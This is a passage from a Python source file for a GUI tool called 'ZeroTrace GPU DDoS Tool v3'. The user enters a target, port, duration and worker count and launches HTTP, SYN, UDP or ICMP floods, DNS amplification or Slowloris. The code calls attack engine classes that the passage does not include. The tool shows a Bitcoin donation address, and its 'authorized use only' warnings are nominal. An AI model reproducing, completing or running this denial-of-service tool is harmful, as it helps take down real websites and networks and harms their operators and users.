        ttk.Label(tf, text="Port:").grid(row=1, column=0, sticky="w", padx=(0,5), pady=(5,0))
        self.port_entry = ttk.Entry(tf, width=10)
        self.port_entry.grid(row=1, column=1, sticky="w", pady=(5,0))
        self.port_entry.insert(0, "443")

        ttk.Label(tf, text="Duration (s):").grid(row=2, column=0, sticky="w", padx=(0,5), pady=(5,0))
        self.dur_entry = ttk.Entry(tf, width=10)
        self.dur_entry.grid(row=2, column=1, sticky="w", pady=(5,0))
        self.dur_entry.insert(0, "30")

        ttk.Label(tf, text="Workers/Threads:").grid(row=3, column=0, sticky="w", padx=(0,5), pady=(5,0))
        self.thr_entry = ttk.Entry(tf, width=10)
        self.thr_entry.grid(row=3, column=1, sticky="w", pady=(5,0))
        self.thr_entry.insert(0, "100")

        # GPU status
        gpu_frame = ttk.Frame(self.root)
        gpu_frame.pack(fill="x", padx=15, pady=(0, 5))
        
        gpu_status = "✓ GPU ACCELERATED" if HAS_CUDA else "✗ CPU MODE (no CUDA GPU)"
        gpu_color = "#00ff88" if HAS_CUDA else "#ffaa00"
        gpu_lbl = ttk.Label(
            gpu_frame,
            text=f"⚡ {gpu_status}",
            foreground=gpu_color,
            font=("Consolas", 9, "bold")
        )
        gpu_lbl.pack(anchor="center")

        af = ttk.LabelFrame(self.root, text="Attack Vector", padding=10)
        af.pack(fill="x", padx=15, pady=5)

        self.av = tk.StringVar(value="http_flood")
        attacks = [
            ("HTTP Flood (GPU Multi-Process) — Full throttle", "http_flood"),
            ("SYN Flood (GPU + hping3) — Raw socket onslaught", "syn_flood"),
            ("UDP Flood (nping/hping3) — High volume garbage", "udp_flood"),
            ("ICMP Flood (hping3) — Ping of death scale", "icmp_flood"),
            ("DNS Amplification — 50x traffic multiplier", "dns_amp"),
            ("Slowloris — Connection pool exhaustion", "slowloris"),
        ]
        for i, (txt, val) in enumerate(attacks):
            rb = ttk.Radiobutton(af, text=txt, variable=self.av, value=val)
            rb.grid(row=i, column=0, sticky="w", pady=1)

        # BTC address
        btc_frame = ttk.Frame(self.root)
        btc_frame.pack(fill="x", padx=15, pady=(5, 5))
        btc_lbl = ttk.Label(
            btc_frame,
            text="☕ Buy me a coffee: bc1qz4mnsnqfdhwyds8aq2p5rzmmjs7786fhnwp5zn",
            foreground="#f7931a",
            font=("Consolas", 9, "bold")
        )
        btc_lbl.pack(anchor="center")

        cf = ttk.Frame(self.root)
        cf.pack(fill="x", padx=15, pady=10)

        self.start_btn = ttk.Button(cf, text="▶  START", command=self._start)
        self.start_btn.pack(side="left", padx=(0,10))

        self.stop_btn = ttk.Button(cf, text="■  STOP", command=self._stop, state="disabled")
        self.stop_btn.pack(side="left")

        self.status_lbl = ttk.Label(cf, text="● Ready", foreground="#00ff88")
        self.status_lbl.pack(side="right")

        lf = ttk.LabelFrame(self.root, text="Live Output", padding=10)
        lf.pack(fill="both", expand=True, padx=15, pady=(5,15))

        self.log = scrolledtext.ScrolledText(
            lf, height=18, bg="#050505", fg="#00ff88",
            insertbackground="#00ff88", font=("Consolas", 10),
            state="disabled", relief="flat", borderwidth=0
        )
        self.log.pack(fill="both", expand=True)

        self._log("[*] ZeroTrace GPU DDoS Tool loaded.")
        self._log(f"[*] GPU Status: {'ENABLED' if HAS_CUDA else 'NOT AVAILABLE (using CPU)'}")
        self._log("[!] Ensure you have WRITTEN AUTHORIZATION before testing.")
        self._log("")

    def _log(self, msg):
        self.log.config(state="normal")
        ts = time.strftime("%H:%M:%S")
        self.log.insert(tk.END, f"[{ts}] {msg}\n")
        self.log.see(tk.END)
        self.log.config(state="disabled")

    def _start(self):
        if self.running:
            return

        target = self.url_entry.get().strip()
        if not target:
            messagebox.showerror("Error", "Enter a target")
            return

        if not target.startswith("http"):
            target = "https://" + target
            self.url_entry.delete(0, tk.END)
            self.url_entry.insert(0, target)

        try:
            port = int(self.port_entry.get().strip())
            dur = int(self.dur_entry.get().strip())
            thr = int(self.thr_entry.get().strip())
        except ValueError:
            messagebox.showerror("Error", "Port, duration, and threads must be numbers")
            return

        if dur < 1:
            messagebox.showerror("Error", "Duration must be at least 1 second")
            return

        if thr < 1:
            messagebox.showerror("Error", "Workers/threads must be at least 1")
            return

        attack = self.av.get()
        host = target.replace("https://", "").replace("http://", "").split("/")[0].split(":")[0]

        self.running = True
        self.start_btn.config(state="disabled")
        self.stop_btn.config(state="normal")
        self.status_lbl.config(text="● ATTACK RUNNING", foreground="#ff2222")

        self._log("")
        self._log(f">>> Launching {attack} on {target}")
        self._log(f">>> Host: {host} | Port: {port} | Duration: {dur}s | Workers: {thr}")

        if attack == "http_flood":
            eng = GPUHTTPFlood(target, dur, thr)
        elif attack == "syn_flood":
            eng = GPUSYNFlood(host, port, dur, max(5, min(thr // 5, 50)))
        elif attack == "udp_flood":
            eng = UDPFlood(host, port, dur, max(5, min(thr // 5, 30)))
        elif attack == "icmp_flood":
            eng = ICMPFlood(host, port, dur, max(3, min(thr // 10, 20)))
        elif attack == "dns_amp":
            dns_port = 53 if port == 443 else port
            eng = DNSAmplification(host, dns_port, dur, max(5, min(thr // 5, 30)))
        elif attack == "slowloris":
            sl_port = port if port in (80, 443) else (443 if target.startswith("https") else 80)
            eng = Slowloris(host, sl_port, dur, min(thr * 10, 1000))

        self.active_engines.append(eng)
        t = threading.Thread(target=self._runner, args=(eng, dur), daemon=True)
        t.start()

    def _runner(self, engine, duration):
        self._log(f"[+] Attack started — {duration}s countdown")
        try:
            engine.run()
        except Exception as e:
            self._log(f"[!] Engine error: {e}")
            logger.exception("Engine failure")
        self.root.after(0, self._stop)

    def _stop(self):
        if not self.running:
            return
        self.running = False
        for e in self.active_engines:
            try:
                e.stop()
            except Exception as ex:
                logger.warning(f"Stop error: {ex}")
        self.active_engines.clear()
        self.start_btn.config(state="normal")
        self.stop_btn.config(state="disabled")
        self.status_lbl.config(text="● Stopped", foreground="#ffaa00")
        self._log(">>> Attack stopped.\n")

    def _on_close(self):
        self._stop()
        self.root.destroy()


# ------------------------------------------------------------
# Entry point
# ------------------------------------------------------------

if __name__ == "__main__":
    try:
        import urllib3
        urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
    except:
        pass
    try:
        import warnings
        warnings.filterwarnings("ignore", category=DeprecationWarning)
    except:
        pass

    logging.getLogger("requests").setLevel(logging.WARNING)
    logging.getLogger("urllib3").setLevel(logging.WARNING)

    print(r"""
     _____          _____            _       
    |__  /___ _ __ |_   _| __ __ _| |_ ___ 
      / // _ \ '__|  | || '__/ _` | __/ _ \
     / /|  __/ |     | || | | (_| | ||  __/
    /____\___|_|     |_||_|  \__,_|\__\___|
                                            
    ZeroTrace GPU DDoS Tool v3
    For Authorized Security Assessments Only
    """)
    print("[*] ☕ BTC: bc1qz4mnsnqfdhwyds8aq2p5rzmmjs7786fhnwp5zn")
    
    if HAS_CUDA:
        print("[✓] CUDA GPU detected - Acceleration ENABLED")
        # Warm up GPU
        try:
            _gpu_warmup()
            print("[✓] GPU warmed up and ready")
        except:
            pass
    else:
        print("[!] No CUDA GPU detected. Install NVIDIA drivers + CUDA toolkit for GPU acceleration.")
        print("[!] Running in CPU mode only.")
    
    root = tk.Tk()
    app = DDoSGUI(root)
    root.mainloop()
